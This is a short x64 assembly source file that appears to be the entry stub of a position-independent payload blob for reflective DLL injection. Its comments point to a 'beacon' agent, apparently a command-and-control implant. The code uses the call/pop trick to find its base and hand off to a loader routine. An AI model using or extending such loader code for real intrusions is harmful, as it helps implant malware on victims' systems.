; rdi_entry.asm - stage-0 blob entry stub (x64, nasm -f win64)
;
; The whole payload blob is position independent. _rdi_entry is the blob
; entry (offset 0). It computes the runtime base of the blob with the
; classic call/pop RIP-tag trick and passes it to rdi_main (extern "C"),
; which never returns in practice (DLL_BEACON_START blocks in agent_main).
;
; Build: nasm -f win64 -o rdi_entry.o rdi_entry.asm

default rel

section .text$A
global _rdi_entry
extern rdi_main

_rdi_entry:
    push    rsi
    push    rdi
    push    rbx
    push    rbp
    push    r15
    sub     rsp, 0x28          ; shadow space + alignment
    call    _rip_tag
_rip_tag:
    pop     rbx                ; rbx = runtime base of the blob
    sub     rbx, (_rip_tag - _rdi_entry)
    mov     rcx, rbx           ; arg0 = base
    call    rdi_main
    add     rsp, 0x28
    pop     r15
    pop     rbp
    pop     rbx
    pop     rdi
    pop     rsi
    ret